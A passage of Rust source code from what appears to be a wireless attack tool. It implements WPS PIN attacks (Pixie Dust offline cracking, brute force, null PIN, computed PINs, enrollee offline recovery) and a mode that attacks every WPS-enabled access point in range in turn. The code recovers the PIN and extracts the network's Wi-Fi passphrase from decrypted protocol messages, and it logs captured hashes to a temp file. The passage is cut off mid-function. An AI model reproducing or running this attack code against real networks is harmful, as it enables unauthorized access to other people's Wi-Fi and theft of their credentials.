    /// Parse M3 from AP: extract E-Hash1, E-Hash2.
    fn parse_m3(&mut self, wps_body: &[u8]) -> bool {
        let msg = match parse_wps_message(wps_body) {
            Some(m) if m.msg_type == WpsMessageType::M3 => m,
            _ => return false,
        };

        if let Some(eh1) = msg.e_hash1 {
            self.e_hash1 = eh1;
        } else {
            return false;
        }
        if let Some(eh2) = msg.e_hash2 {
            self.e_hash2 = eh2;
        } else {
            return false;
        }

        {
            use std::io::Write;
            if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open("/tmp/wps_crypto_debug.txt") {
                let hexs = |b: &[u8]| b.iter().map(|x| format!("{:02x}", x)).collect::<String>();
                let _ = writeln!(f, "M3BODY={}\nEHASH1={}\nEHASH2={}", hexs(wps_body), hexs(&self.e_hash1), hexs(&self.e_hash2));
            }
        }
        self.last_msg_body = wps_body.to_vec();
        true
    }

    /// Parse M5 from AP: decrypt E-S1 from encrypted settings. First half correct!
    fn parse_m5(&mut self, wps_body: &[u8]) -> bool {
        let msg = match parse_wps_message(wps_body) {
            Some(m) if m.msg_type == WpsMessageType::M5 => m,
            _ => return false,
        };

        if let Some(enc) = &msg.encrypted_settings {
            if let Some(plaintext) = decrypt_encrypted_settings(&self.keywrapkey, &self.authkey, enc) {
                if let Some(es1_data) = tlv_find(&plaintext, attr::E_SNONCE1) {
                    if es1_data.len() == 16 {
                        self.e_s1.copy_from_slice(es1_data);
                        self.has_e_s1 = true;
                    }
                }
            }
        }

        self.last_msg_body = wps_body.to_vec();
        self.has_e_s1
    }

    /// Parse M7 from AP: decrypt E-S2 + extract WiFi credentials (SSID + PSK).
    fn parse_m7(&mut self, wps_body: &[u8]) -> Option<String> {
        let msg = match parse_wps_message(wps_body) {
            Some(m) if m.msg_type == WpsMessageType::M7 => m,
            _ => return None,
        };

        if let Some(enc) = &msg.encrypted_settings {
            if let Some(plaintext) = decrypt_encrypted_settings(&self.keywrapkey, &self.authkey, enc) {
                // Extract E-S2
                if let Some(es2_data) = tlv_find(&plaintext, attr::E_SNONCE2) {
                    if es2_data.len() == 16 {
                        self.e_s2.copy_from_slice(es2_data);
                        self.has_e_s2 = true;
                    }
                }

                // Extract credentials
                if let Some((psk, _ssid)) = extract_credentials_from_settings(&plaintext) {
                    if !psk.is_empty() {
                        self.last_msg_body = wps_body.to_vec();
                        return Some(psk);
                    }
                }
            }
        }

        None
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  WpsAttack — the attack engine (SharedAdapter architecture)
// ═══════════════════════════════════════════════════════════════════════════════

/// WPS attack engine.
pub struct WpsAttack {
    params: WpsParams,
    info: Arc<Mutex<WpsInfo>>,
    events: Arc<EventRing<WpsEvent>>,
    running: Arc<AtomicBool>,
    done: Arc<AtomicBool>,
    /// Skip current sub-attack in Auto mode (one-shot, cleared by engine).
    skip_attack: Arc<AtomicBool>,
    /// Skip current target in --all mode (one-shot, cleared by engine).
    skip_target: Arc<AtomicBool>,
}

impl WpsAttack {
    pub fn new(params: WpsParams) -> Self {
        Self {
            params,
            info: Arc::new(Mutex::new(WpsInfo::default())),
            events: Arc::new(EventRing::new(1024)),
            running: Arc::new(AtomicBool::new(false)),
            done: Arc::new(AtomicBool::new(false)),
            skip_attack: Arc::new(AtomicBool::new(false)),
            skip_target: Arc::new(AtomicBool::new(false)),
        }
    }

    /// Signal to skip the current sub-attack (e.g., move to next in Auto chain).
    pub fn skip_attack(&self) {
        self.skip_attack.store(true, Ordering::SeqCst);
    }

    /// Signal to skip the current target (move to next AP in --all mode).
    pub fn skip_target(&self) {
        self.skip_target.store(true, Ordering::SeqCst);
    }

    /// Start the WPS attack on a background thread.
    ///
    /// Targets come from the scanner's Ap structs — NOT from params.
    /// Single target = `vec![ap]`. Multi-target = all WPS-enabled APs.
    /// This follows the PMKID golden pattern.
    pub fn start(&self, shared: SharedAdapter, targets: Vec<Ap>) {
        let info = Arc::clone(&self.info);
        let events = Arc::clone(&self.events);
        let running = Arc::clone(&self.running);
        let done = Arc::clone(&self.done);
        let skip_attack = Arc::clone(&self.skip_attack);
        let skip_target = Arc::clone(&self.skip_target);
        let params = self.params.clone();

        running.store(true, Ordering::SeqCst);
        done.store(false, Ordering::SeqCst);
        skip_attack.store(false, Ordering::SeqCst);
        skip_target.store(false, Ordering::SeqCst);
        {
            let mut info = info.lock().unwrap_or_else(|e| e.into_inner());
            info.running = true;
            info.start_time = Instant::now();
            info.attack_type = params.attack_type;
            info.target_total = targets.len() as u32;
            if let Some(first) = targets.first() {
                info.bssid = first.bssid;
                info.ssid = first.ssid.clone();
                info.channel = first.channel;
            }
            info.phase = if targets.is_empty() { WpsPhase::Done } else { WpsPhase::KeyGeneration };
        }

        thread::Builder::new()
            .name("wps".into())
            .spawn(move || {
                let reader = shared.subscribe("wps");
                let tx_fb = shared.tx_feedback();
                tx_fb.reset();
                run_wps_multi(&shared, &reader, &targets, &params, &info, &events, &running, &skip_attack, &skip_target, &tx_fb);
                running.store(false, Ordering::SeqCst);
                done.store(true, Ordering::SeqCst);
                {
                    let mut info = info.lock().unwrap_or_else(|e| e.into_inner());
                    info.running = false;
                    info.phase = WpsPhase::Done;
                    info.tx_feedback = tx_fb.snapshot();
                }
            })
            .expect("failed to spawn wps thread");
    }

    pub fn signal_stop(&self) {
        self.running.store(false, Ordering::SeqCst);
    }

    pub fn is_done(&self) -> bool {
        self.done.load(Ordering::SeqCst)
    }

    #[allow(dead_code)]
    pub fn is_running(&self) -> bool {
        self.running.load(Ordering::SeqCst)
    }

    pub fn info(&self) -> WpsInfo {
        self.info.lock().unwrap_or_else(|e| e.into_inner()).clone()
    }

    pub fn events(&self) -> Vec<WpsEvent> {
        self.events.drain()
    }

    #[allow(dead_code)]
    pub fn name(&self) -> &'static str {
        "wps"
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Multi-target orchestrator — iterates targets sequentially
// ═══════════════════════════════════════════════════════════════════════════════

fn run_wps_multi(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    targets: &[Ap],
    params: &WpsParams,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    skip_attack: &Arc<AtomicBool>,
    skip_target: &Arc<AtomicBool>,
    tx_fb: &crate::core::TxFeedback,
) {
    let attack_start = Instant::now();
    let attack_id = next_attack_id();

    // Emit AttackStarted — first target info for the initial delta
    if let Some(first) = targets.first() {
        shared.emit_updates(vec![StoreUpdate::AttackStarted {
            id: attack_id,
            attack_type: AttackType::Wps,
            target_bssid: first.bssid,
            target_ssid: first.ssid.clone(),
            target_channel: first.channel,
        }]);
    }

    for (idx, target) in targets.iter().enumerate() {
        if !running.load(Ordering::SeqCst) { break; }
        skip_target.store(false, Ordering::SeqCst); // reset per target
        skip_attack.store(false, Ordering::SeqCst);

        // Inter-target delay (skip first)
        if idx > 0 && params.inter_target_delay > Duration::ZERO {
            thread::sleep(params.inter_target_delay);
        }

        // Update info for this target
        {
            let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
            i.target_index = idx as u32 + 1;
            i.bssid = target.bssid;
            i.ssid = target.ssid.clone();
            i.channel = target.channel;
            i.rssi = target.rssi;
            i.vendor = target.vendor.clone();
            i.wifi_gen = match target.wifi_gen {
                crate::protocol::ieee80211::WifiGeneration::Legacy => "Legacy".to_string(),
                crate::protocol::ieee80211::WifiGeneration::Wifi4 => "WiFi4".to_string(),
                crate::protocol::ieee80211::WifiGeneration::Wifi5 => "WiFi5".to_string(),
                crate::protocol::ieee80211::WifiGeneration::Wifi6 => "WiFi6".to_string(),
                crate::protocol::ieee80211::WifiGeneration::Wifi6e => "WiFi6E".to_string(),
                crate::protocol::ieee80211::WifiGeneration::Wifi7 => "WiFi7".to_string(),
            };
            i.wps_version = target.wps_version;
            i.wps_device_name = target.wps_device_name.clone();
            i.status = WpsStatus::InProgress;
            i.current_pin = String::new();
            i.attempts = 0;
            i.attempts_half1 = 0;
            i.attempts_half2 = 0;
            i.half1_found = false;
            i.half1_pin = String::new();
            i.pin_found = None;
            i.psk_found = None;
            i.has_pixie_data = false;
            i.ap_manufacturer = String::new();
            i.ap_model_name = String::new();
            i.ap_model_number = String::new();
            i.ap_serial_number = String::new();
            i.ap_device_name = String::new();
            i.elapsed = attack_start.elapsed();
            i.tx_feedback = tx_fb.snapshot();
        }

        push_event(shared, events, attack_start, WpsEventKind::TargetStarted {
            bssid: target.bssid,
            ssid: target.ssid.clone(),
            channel: target.channel,
            index: idx as u32 + 1,
            total: targets.len() as u32,
        }, attack_id);

        // Run single target attack
        let target_start = Instant::now();
        run_wps_attack_single(shared, reader, target, params, info, events, running, skip_attack, attack_start, attack_id);
        let target_elapsed = target_start.elapsed();

        // Check skip_target signal
        if skip_target.load(Ordering::SeqCst) {
            push_event(shared, events, attack_start, WpsEventKind::TargetSkipped { idx: idx + 1 }, attack_id);
        }

        // Collect result
        let result_info = info.lock().unwrap_or_else(|e| e.into_inner()).clone();
        let result = WpsResult {
            bssid: target.bssid,
            ssid: target.ssid.clone(),
            channel: target.channel,
            status: result_info.status,
            pin: result_info.pin_found.clone(),
            psk: result_info.psk_found.clone(),
            attempts: result_info.attempts,
            elapsed: target_elapsed,
            manufacturer: result_info.ap_manufacturer.clone(),
            model: result_info.ap_model_name.clone(),
            device_name: result_info.ap_device_name.clone(),
            max_phase: result_info.phase,
            detail: result_info.detail.clone(),
        };

        let is_success = result.status == WpsStatus::Success;

        push_event(shared, events, attack_start, WpsEventKind::TargetComplete {
            bssid: target.bssid,
            ssid: target.ssid.clone(),
            status: result.status,
            elapsed_ms: target_elapsed.as_millis() as u64,
        }, attack_id);

        // Emit counters after each target (natural batch point)
        emit_counters(shared, attack_id, info, attack_start, tx_fb);

        {
            let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
            i.results.push(result);
            i.results_count += 1;
            if is_success {
                i.success_count += 1;
            }
        }
    }

    // Build and store final result
    {
        let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
        let final_result = WpsFinalResult {
            results: i.results.clone(),
            total_attempts: i.results.iter().map(|r| r.attempts).sum(),
            pins_found: i.success_count,
            elapsed: attack_start.elapsed(),
        };
        i.final_result = Some(final_result);
        i.elapsed = attack_start.elapsed();
        let elapsed_secs = i.elapsed.as_secs_f64();
        if elapsed_secs > 0.0 {
            i.frames_per_sec = i.frames_sent as f64 / elapsed_secs;
        }
        i.tx_feedback = tx_fb.snapshot();
    }

    // Final summary event
    let final_info = info.lock().unwrap_or_else(|e| e.into_inner()).clone();
    push_event(shared, events, attack_start, WpsEventKind::AttackComplete {
        status: if final_info.success_count > 0 { WpsStatus::Success } else { final_info.status },
        elapsed: attack_start.elapsed(),
        attempts: final_info.results_count,
    }, attack_id);

    // Emit AttackComplete with final results
    shared.emit_updates(vec![StoreUpdate::AttackComplete {
        id: attack_id,
        attack_type: AttackType::Wps,
        result: AttackResult::Wps {
            pin_found: final_info.pin_found,
            psk_found: final_info.psk_found,
            attempts: final_info.results.iter().map(|r| r.attempts).sum(),
            results: final_info.results,
        },
    }]);
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Single-target attack — DH keygen + exchange dispatch
// ═══════════════════════════════════════════════════════════════════════════════

fn random_local_mac() -> MacAddress {
    let mut b = [0u8; 6];
    let _ = getrandom::getrandom(&mut b);
    b[0] = (b[0] & 0xFE) | 0x02;
    MacAddress::new(b)
}

fn run_wps_attack_single(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    target: &Ap,
    params: &WpsParams,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    skip_attack: &Arc<AtomicBool>,
    start: Instant,
    attack_id: AttackId,
) {
    let our_mac = shared.mac();
    let bssid = target.bssid;
    let channel = target.channel;

    // TX options: max range + ACK feedback, chip-aware rate selection
    let has_he = shared.caps().contains(ChipCaps::HE);
    let tx_opts = TxOptions::max_range_ack(channel, has_he);

    // Lock channel
    if channel > 0 {
        if let Err(e) = shared.lock_channel(channel, "wps") {
            push_event(shared, events, start, WpsEventKind::Error {
                message: format!("Channel lock failed: {}", e),
            }, attack_id);
            set_status(info, WpsStatus::Error);
            return;
        }
        push_event(shared, events, start, WpsEventKind::ChannelLocked {
            channel,
        }, attack_id);
        shared.set_attack_target(&target.bssid.0);
        if params.channel_settle > Duration::ZERO {
            thread::sleep(params.channel_settle);
        }

    }

    // Generate DH keypair.
    // For multi-exchange modes (ComputedPin, Auto, BruteForce), use fast 32-byte keys.
    // For single-exchange modes (PixieDust, NullPin), use full 192-byte keys.
    set_phase(shared, info, WpsPhase::KeyGeneration, attack_id);
    set_detail(info, "Generating 1536-bit DH keypair (modular exponentiation)...");
    let keygen_start = Instant::now();

    let use_fast_dh = matches!(params.attack_type,
        WpsAttackType::ComputedPin | WpsAttackType::Auto | WpsAttackType::BruteForce | WpsAttackType::OfflinePin);
    let dh_result = if use_fast_dh {
        wps_dh_generate_fast()
    } else {
        wps_dh_generate()
    };
    let (privkey, pubkey) = match dh_result {
        Some((priv_k, pub_k)) => (priv_k, pub_k),
        None => {
            push_event(shared, events, start, WpsEventKind::Error {
                message: "DH keypair generation failed".to_string(),
            }, attack_id);
            set_status(info, WpsStatus::Error);
            shared.unlock_channel();
            return;
        }
    };

    push_event(shared, events, start, WpsEventKind::KeyGenerated {
        elapsed_ms: keygen_start.elapsed().as_millis() as u64,
    }, attack_id);

    if !running.load(Ordering::SeqCst) {
        set_status(info, WpsStatus::Stopped);
        shared.unlock_channel();
        return;
    }

    let mut session = WpsSession::new(our_mac, privkey, pubkey);

    // Helper: check if we should stop or skip
    let should_continue = || running.load(Ordering::SeqCst) && !skip_attack.load(Ordering::SeqCst);
    let is_success = || matches!(info.lock().unwrap_or_else(|e| e.into_inner()).status, WpsStatus::Success);

    // Dispatch based on attack type
    if let Some(pin) = params.single_pin.clone() {
        run_single_pin(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
            &pin, target.capability, &target.supported_rates, attack_id);
        shared.unlock_channel();
        return;
    }
    match params.attack_type {
        WpsAttackType::PixieDust => {
            run_pixie_dust(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                target.capability, &target.supported_rates, attack_id);

            let status = info.lock().unwrap_or_else(|e| e.into_inner()).status;
            if !matches!(status, WpsStatus::Success) && running.load(Ordering::SeqCst) {
                run_enrollee_offline(shared, reader, bssid, &target.ssid, params, info, events, running, start, &tx_opts, target.capability, &target.supported_rates, attack_id);
            }
        }
        WpsAttackType::OfflinePin => {
            run_enrollee_offline(shared, reader, bssid, &target.ssid, params, info, events, running, start, &tx_opts, target.capability, &target.supported_rates, attack_id);
        }
        WpsAttackType::BruteForce => {
            run_brute_force(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                target.capability, &target.supported_rates, attack_id);
        }
        WpsAttackType::NullPin => {
            run_null_pin(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                target.capability, &target.supported_rates, attack_id);
        }
        WpsAttackType::ComputedPin => {
            run_computed_pins(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                target.capability, &target.supported_rates, &None, attack_id);
        }
        WpsAttackType::Auto => {
            // Unattended smart chain: Enrollee Offline PIN → Pixie Dust → Computed PINs → Null PIN.
            { info.lock().unwrap_or_else(|e| e.into_inner()).sub_attacks.clear(); }

            let push_sub = |info: &Arc<Mutex<WpsInfo>>, name: &str, active: bool| {
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.sub_attacks.push(SubAttackInfo {
                    name: name.to_string(),
                    status: WpsStatus::InProgress,
                    detail: String::new(),
                    elapsed: Duration::ZERO,
                    active,
                });
            };
            let finish_sub = |info: &Arc<Mutex<WpsInfo>>, status: WpsStatus, detail: &str, elapsed: Duration| {
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                if let Some(last) = i.sub_attacks.last_mut() {
                    last.status = status;
                    last.detail = detail.to_string();
                    last.elapsed = elapsed;
                    last.active = false;
                }
            };

            // 1. Enrollee-role offline PIN attack (AP Registrar: R-Hash1/R-Hash2 recovery).
            if should_continue() {
                skip_attack.store(false, Ordering::SeqCst);
                push_sub(info, "Enrollee Offline PIN", true);
                let sub_start = Instant::now();
                run_enrollee_offline(shared, reader, bssid, &target.ssid, params, info, events, running, start, &tx_opts,
                    target.capability, &target.supported_rates, attack_id);
                let sub_elapsed = sub_start.elapsed();
                let (cur_status, detail) = {
                    let i = info.lock().unwrap_or_else(|e| e.into_inner());
                    (i.status, i.detail.clone())
                };
                if matches!(cur_status, WpsStatus::Success) {
                    finish_sub(info, WpsStatus::Success, "PIN recovered offline", sub_elapsed);
                } else if matches!(cur_status, WpsStatus::Locked) {
                    finish_sub(info, WpsStatus::Locked, &detail, sub_elapsed);
                    skip_attack.store(true, Ordering::SeqCst);
                } else {
                    finish_sub(info, cur_status, &detail, sub_elapsed);
                }
            }

            // 2. Pixie Dust (Registrar-role capture).
            if !is_success() && should_continue() {
                skip_attack.store(false, Ordering::SeqCst);
                push_sub(info, "Pixie Dust", true);
                let sub_start = Instant::now();
                run_pixie_dust(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                    target.capability, &target.supported_rates, attack_id);
                let sub_elapsed = sub_start.elapsed();
                let cur_status = info.lock().unwrap_or_else(|e| e.into_inner()).status;
                if matches!(cur_status, WpsStatus::Success) {
                    finish_sub(info, WpsStatus::Success, "PIN cracked!", sub_elapsed);
                } else {
                    let phase = info.lock().unwrap_or_else(|e| e.into_inner()).phase;
                    let detail = match phase {
                        WpsPhase::PixieCracking | WpsPhase::Done => "no weak nonces".to_string(),
                        _ => format!("timeout at {}", phase.short_label()),
                    };
                    let status = if matches!(cur_status, WpsStatus::PixieDataOnly) { WpsStatus::PixieDataOnly } else { cur_status };
                    finish_sub(info, status, &detail, sub_elapsed);
                }
            }

            // 3. Computed PINs.
            if !is_success() && should_continue() {
                skip_attack.store(false, Ordering::SeqCst);
                push_sub(info, "Computed PINs", true);
                let sub_start = Instant::now();
                run_computed_pins(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                    target.capability, &target.supported_rates, &None, attack_id);
                let sub_elapsed = sub_start.elapsed();
                let cur_status = info.lock().unwrap_or_else(|e| e.into_inner()).status;
                if matches!(cur_status, WpsStatus::Success) {
                    finish_sub(info, WpsStatus::Success, "PIN matched!", sub_elapsed);
                } else {
                    let detail = {
                        let i = info.lock().unwrap_or_else(|e| e.into_inner());
                        if i.pin_found.is_some() { "found".to_string() } else { "no candidates".to_string() }
                    };
                    finish_sub(info, cur_status, &detail, sub_elapsed);
                }
            }

            // 4. Null PIN.
            if !is_success() && should_continue() {
                skip_attack.store(false, Ordering::SeqCst);
                push_sub(info, "Null PIN", true);
                let sub_start = Instant::now();
                run_null_pin(shared, reader, bssid, &target.ssid, params, &mut session, info, events, running, start, &tx_opts,
                    target.capability, &target.supported_rates, attack_id);
                let sub_elapsed = sub_start.elapsed();
                let cur_status = info.lock().unwrap_or_else(|e| e.into_inner()).status;
                let detail = info.lock().unwrap_or_else(|e| e.into_inner()).detail.clone();
                if matches!(cur_status, WpsStatus::Success) {
                    finish_sub(info, WpsStatus::Success, "PIN accepted!", sub_elapsed);
                } else {
                    finish_sub(info, cur_status, &detail, sub_elapsed);
                }
            }
        }
    }

    // Unlock channel
    shared.unlock_channel();
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Pixie Dust — single exchange + offline crack
// ═══════════════════════════════════════════════════════════════════════════════

fn run_pixie_dust(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    session: &mut WpsSession,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) {
    session.pin = "12345670".to_string(); // default PIN for Pixie Dust exchange

    // Run exchange to M4 (we only need M4 for Pixie Dust)
    let result = wps_single_exchange(
        shared, reader, bssid, ssid, params, session, info, events, running, start, tx_opts, 0,
        ap_capability, ap_rates, attack_id,
    );

    match result {
        ExchangeResult::GotM4 => {
            // We have E-Hash1/E-Hash2 from M3 for offline cracking
            {
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.has_pixie_data = true;
            }
            push_event(shared, events, start, WpsEventKind::PixieDataExtracted {
                has_r_s1: true, // We're Registrar — we always know R-S1
            }, attack_id);

            // Offline crack
            set_phase(shared, info, WpsPhase::PixieCracking, attack_id);
            set_detail(info, "Running Pixie Dust offline crack (testing PRNG modes)...");
            push_event(shared, events, start, WpsEventKind::PixieCrackStarted, attack_id);

            let crack_start = Instant::now();
            if let Some((pin, mode)) = pixie_crack_enhanced(session, shared, events, start, attack_id) {
                push_event(shared, events, start, WpsEventKind::PixieCrackSuccess {
                    pin: pin.clone(),
                    elapsed_ms: crack_start.elapsed().as_millis() as u64,
                }, attack_id);
                let _ = mode; // mode already logged via PixiePrngRecovered event
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.pin_found = Some(pin.clone());
                drop(i);
                // Finish the WPS enrollment with the recovered PIN to obtain the actual PSK.
                send_nack(shared, session, &bssid, tx_opts, info, events, start);
                send_disassoc(shared, bssid, tx_opts, info, events, start, attack_id);
                thread::sleep(Duration::from_millis(300));
                session.reset_for_new_attempt();
                session.pin = pin.clone();
                set_status(info, WpsStatus::InProgress);
                let result = wps_single_exchange(
                    shared, reader, bssid, ssid, params, session, info, events, running, start,
                    tx_opts, 2, ap_capability, ap_rates, attack_id,
                );
                if let ExchangeResult::PinCorrect { psk } = result {
                    set_status(info, WpsStatus::Success);
                    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                    i.pin_found = Some(pin.clone());
                    i.psk_found = Some(psk.clone());
                    push_event(shared, events, start, WpsEventKind::PinSuccess { pin, psk }, attack_id);
                } else {
                    set_status(info, WpsStatus::PinFoundNoPsk);
                }
            } else {
                push_event(shared, events, start, WpsEventKind::PixieCrackFailed, attack_id);
                set_status(info, WpsStatus::PixieDataOnly);
            }
        }
        ExchangeResult::Stopped => set_status(info, WpsStatus::Stopped),
        ExchangeResult::AuthFailed => set_status(info, WpsStatus::AuthFailed),
        ExchangeResult::AssocFailed => set_status(info, WpsStatus::AssocFailed),
        ExchangeResult::EapFailed => set_status(info, WpsStatus::EapFailed),
        ExchangeResult::M1Failed => set_status(info, WpsStatus::M1Failed),
        ExchangeResult::M3Failed => set_status(info, WpsStatus::M3Failed),
        ExchangeResult::Locked => set_status(info, WpsStatus::Locked),
        _ => set_status(info, WpsStatus::Error),
    }

    // Cleanup: send NACK + disassoc
    send_nack(shared, session, &bssid, tx_opts, info, events, start);
    send_disassoc(shared, bssid, tx_opts, info, events, start, attack_id);
}


// ═══════════════════════════════════════════════════════════════════════════════
//  Enrollee-role offline PIN attack (AP as Registrar)
// ═══════════════════════════════════════════════════════════════════════════════

struct EnrolleeCtx {
    our_mac: MacAddress,
    privkey: Vec<u8>,
    pubkey: Vec<u8>,
    e_nonce: [u8; 16],
    r_nonce: [u8; 16],
    uuid_e: [u8; 16],
    ap_pub: Vec<u8>,
    eap_id: u8,
    authkey: [u8; 32],
    keywrapkey: [u8; 16],
    last_body: Vec<u8>,
}

impl EnrolleeCtx {
    fn new(our_mac: MacAddress) -> Option<Self> {
        let (privkey, pubkey) = wps_dh_generate_fast()?;
        let mut e_nonce = [0u8; 16];
        let mut uuid_e = [0u8; 16];
        getrandom::getrandom(&mut e_nonce).ok()?;
        getrandom::getrandom(&mut uuid_e).ok()?;
        if let Ok(hex) = std::env::var("ATLAS_UUID_E") {
            if hex.len() == 32 {
                let mut parsed = [0u8; 16];
                let mut ok = true;
                for i in 0..16 {
                    match u8::from_str_radix(&hex[i*2..i*2+2], 16) { Ok(v) => parsed[i] = v, Err(_) => { ok = false; break; } }
                }
                if ok { uuid_e = parsed; }
            }
        }
        Some(Self {
            our_mac,
            privkey,
            pubkey,
            e_nonce,
            r_nonce: [0u8; 16],
            uuid_e,
            ap_pub: Vec::new(),
            eap_id: 0,
            authkey: [0u8; 32],
            keywrapkey: [0u8; 16],
            last_body: Vec::new(),
        })
    }
}

fn build_enrollee_eap_identity_response(id: u8) -> Vec<u8> {
    let identity = b"WFA-SimpleConfig-Enrollee-1-0";
    let eap_len = 5 + identity.len();
    let mut eap = Vec::with_capacity(eap_len);
    eap.push(2);
    eap.push(id);
    eap.extend_from_slice(&(eap_len as u16).to_be_bytes());
    eap.push(1);
    eap.extend_from_slice(identity);
    eap
}

fn build_wps_assoc_ie_enrollee() -> Vec<u8> {
    fn tlv(t: u16, v: &[u8]) -> Vec<u8> {
        let mut out = Vec::with_capacity(4 + v.len());
        out.extend_from_slice(&t.to_be_bytes());
        out.extend_from_slice(&(v.len() as u16).to_be_bytes());
        out.extend_from_slice(v);
        out
    }
    let mut body = Vec::new();
    body.extend(tlv(0x104A, &[0x10]));
    body.extend(tlv(0x1008, &0x008cu16.to_be_bytes()));
    body.extend(tlv(0x100E, &0u16.to_be_bytes()));
    body.extend(tlv(0x103C, &[0x01]));
    body.extend(tlv(0x1049, &[0x00, 0x06, 0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]));
    let mut ie = Vec::with_capacity(2 + 4 + body.len());
    ie.push(221);
    ie.push((4 + body.len()) as u8);
    ie.extend_from_slice(&[0x00, 0x50, 0xF2, 0x04]);
    ie.extend_from_slice(&body);
    ie
}

fn wps_body_auth_offsets(body: &[u8]) -> Option<(usize, usize)> {
    let mut off = 0usize;
    while off + 4 <= body.len() {
        let t = u16::from_be_bytes([body[off], body[off + 1]]);
        let l = u16::from_be_bytes([body[off + 2], body[off + 3]]) as usize;
        if off + 4 + l > body.len() { break; }
        if t == attr::AUTHENTICATOR && l == 8 {
            return Some((off, off + 4));
        }
        off += 4 + l;
    }
    None
}

fn patch_enrollee_auth(ctx: &EnrolleeCtx, body: &mut [u8], prev: &[u8]) -> bool {
    let Some((tlv_off, val_off)) = wps_body_auth_offsets(body) else { return false; };
    let Some(auth) = compute_wps_authenticator(&ctx.authkey, prev, &body[..tlv_off]) else { return false; };
    patch_authenticator_at(body, val_off, &auth);
    true
}

fn verify_enrollee_auth(ctx: &EnrolleeCtx, body: &[u8], prev: &[u8]) -> bool {
    let Some((tlv_off, val_off)) = wps_body_auth_offsets(body) else { return true; };
    let Some(expected) = compute_wps_authenticator(&ctx.authkey, prev, &body[..tlv_off]) else { return false; };
    body.len() >= val_off + 8 && &body[val_off..val_off + 8] == &expected[..]
}

fn enrollee_connect(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    ctx: &mut EnrolleeCtx,
    params: &WpsParams,
    running: &Arc<AtomicBool>,
    tx_opts: &TxOptions,
    info: &Arc<Mutex<WpsInfo>>,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) -> bool {
    let mut auth_ok = false;
    for attempt in 0..=params.auth_retries {
        if !running.load(Ordering::SeqCst) { return false; }
        if attempt > 0 { thread::sleep(params.auth_retry_delay); }
        let auth_frame = frames::build_auth(
            &ctx.our_mac, &bssid, ieee80211::auth_algo::OPEN_SYSTEM, 1, StatusCode::Success,
        );
        tx_frame_repeat(shared, &auth_frame, tx_opts, 3);
        inc_frames_sent(info);
        if let Some(resp) = wait_for_mgmt(reader, &bssid, ieee80211::frame_subtype::AUTH, params.eap_timeout, running) {
            inc_frames_received(info);
            if let Some((_hdr, body)) = frames::parse_auth(&resp) {
                if body.status == 0 && body.seq == 2 { auth_ok = true; break; }
            }
        }
    }
    if !auth_ok { eprintln!("[enrollee] auth failed (no response/status)"); return false; }
    eprintln!("[enrollee] auth ok");

    let wps_ie = build_wps_assoc_ie_enrollee();
    let mut assoc_ok = false;
    for attempt in 0..=params.assoc_retries {
        if !running.load(Ordering::SeqCst) { return false; }
        if attempt > 0 { thread::sleep(params.auth_retry_delay); }
        let mut ies = Vec::with_capacity(256);
        let ssid_bytes = ssid.as_bytes();
        let ssid_len = ssid_bytes.len().min(32) as u8;
        ies.push(0x00); ies.push(ssid_len);
        ies.extend_from_slice(&ssid_bytes[..ssid_len as usize]);
        let exact = std::env::var("ATLAS_ASSOC_EXACT").is_ok();
        let basic_rates: Vec<u8> = if exact {
            vec![0x02, 0x04, 0x0b, 0x16, 0x0c, 0x12, 0x18, 0x24]
        } else if ap_rates.is_empty() {
            vec![0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24]
        } else { ap_rates.iter().take(8).copied().collect() };
        ies.push(0x01); ies.push(basic_rates.len() as u8);
        ies.extend_from_slice(&basic_rates);
        if !exact && ap_rates.len() > 8 {
            let ext: Vec<u8> = ap_rates.iter().skip(8).copied().collect();
            ies.push(50); ies.push(ext.len() as u8);
            ies.extend_from_slice(&ext);
        }
        ies.extend_from_slice(&wps_ie);
        let assoc_caps = if exact { 0x0431 } else { ap_capability & !0x0010 };
        let listen = if exact { 3 } else { 10 };
        if let Some(assoc_frame) = frames::build_assoc_request(&ctx.our_mac, &bssid, assoc_caps, listen, &ies) {
            tx_frame_repeat(shared, &assoc_frame, tx_opts, 3);
            inc_frames_sent(info);
        }
        if let Some(resp) = wait_for_mgmt(reader, &bssid, ieee80211::frame_subtype::ASSOC_RESP, params.eap_timeout, running) {
            inc_frames_received(info);
            if let Some((_hdr, body)) = frames::parse_assoc_response(&resp) {
